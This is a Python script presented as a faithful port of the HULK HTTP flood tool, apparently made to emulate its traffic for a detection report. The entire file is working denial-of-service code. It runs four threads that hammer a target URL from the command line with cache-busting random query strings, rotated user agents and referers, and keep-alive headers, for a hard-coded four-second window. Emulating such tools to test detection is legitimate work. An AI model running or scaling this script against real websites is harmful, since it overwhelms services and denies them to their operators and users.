#!/usr/bin/env python3
"""Source-faithful python3 port of HULK (grafov/hulk hulk.py, originally python2). Same wire form:
random junk query param, UA from the tool's list, Cache-Control: no-cache,
Accept-Charset: ISO-8859-1,utf-8;q=0.7,*;q=0.7, Referer from the tool's fixed list + random suffix,
Keep-Alive: 110-120, Connection: keep-alive. Emulator, labelled synthetic-tool in the report."""
import sys, random, string, threading, urllib.request, time
host_url = sys.argv[1]
host = host_url.split("//",1)[-1].split("/",1)[0]
UAS = [
 'Mozilla/5.0 (X11; U; Linux x86_64; en-US; rv:1.9.1.3) Gecko/20090913 Firefox/3.5.3',
 'Mozilla/5.0 (Windows; U; Windows NT 6.1; en; rv:1.9.1.3) Gecko/20090824 Firefox/3.5.3 (.NET CLR 3.5.30729)',
 'Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; WOW64; Trident/4.0; SLCC2; .NET CLR 2.0.50727; InfoPath.2)',
 'Opera/9.80 (Windows NT 5.2; U; ru) Presto/2.5.22 Version/10.51']
REF = ['http://www.google.com/?q=','http://www.usatoday.com/search/results?q=',
       'http://engadget.search.aol.com/search?q=','http://'+host+'/']
def block(n): return ''.join(chr(random.randint(65,90)) for _ in range(n))
stop = time.time()+4
def worker():
    while time.time()<stop:
        url = host_url + ('&' if '?' in host_url else '?') + block(random.randint(3,10))+'='+block(random.randint(3,10))
        req = urllib.request.Request(url)
        req.add_header('User-Agent', random.choice(UAS))
        req.add_header('Cache-Control','no-cache')
        req.add_header('Accept-Charset','ISO-8859-1,utf-8;q=0.7,*;q=0.7')
        req.add_header('Referer', random.choice(REF)+block(random.randint(5,10)))
        req.add_header('Keep-Alive', str(random.randint(110,120)))
        req.add_header('Connection','keep-alive')
        req.add_header('Host', host)
        try: urllib.request.urlopen(req, timeout=3).read()
        except Exception: pass
ts=[threading.Thread(target=worker) for _ in range(4)]
for t in ts: t.start()
for t in ts: t.join()
print("hulk done")
